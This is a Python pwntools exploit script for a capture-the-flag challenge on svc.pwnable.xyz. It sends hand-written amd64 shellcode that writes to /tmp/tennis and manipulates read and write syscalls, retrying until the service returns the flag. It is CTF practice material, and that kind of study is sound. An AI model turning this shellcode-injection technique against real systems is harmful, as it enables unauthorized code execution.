from pwn import *

exe = ELF("./challenge", checksec=True)

context.binary = exe
context.log_level = "critical"

HOST = "svc.pwnable.xyz"
PORT = 30044

gdbscript = """
decompiler connect ida
set follow-fork-mode child
# b *main+0x107
b *file_write+0x60
"""

# args.LOCAL = True
args.DEBUG = True

def conn():
    if args.LOCAL:
        r = process(exe.path)
        if args.DEBUG:
            gdb.attach(r, gdbscript=gdbscript)
    else:
        r = remote(HOST, PORT)
        
    return r

def increase_size():
    return asm(
        shellcraft.amd64.pushstr(b"/tmp/tennis") + \
        """
        mov rdi, rsp
        xor rsi, rsi
        mov rdx, 0x40
        mov rax, 2
        syscall

        push 0xff
        sub rsp, 504
        mov rdi, rax
        mov rsi, rsp
        mov rdx, 513
        mov rax, 1
        syscall
    """)

def overwrite_read():
    return asm("""
    push 0x1610
    sub rsp, 520
    mov rsi, rsp
    mov rdx, 522
    mov rax, 1
    syscall
    
    mov rax, 0
    syscall
    """)

def main():
    payload = increase_size() + overwrite_read()

    while True:
        r  = conn()
        
        r.sendlineafter(b"(y/n)", b"n")
        r.sendafter(b"program", payload.ljust(4096, b"\x90"))
        
        line = r.recvall()
        if b"FLAG" in line:
            print(line)
            break

        r.close()
        
if __name__ == "__main__":
    main()
    
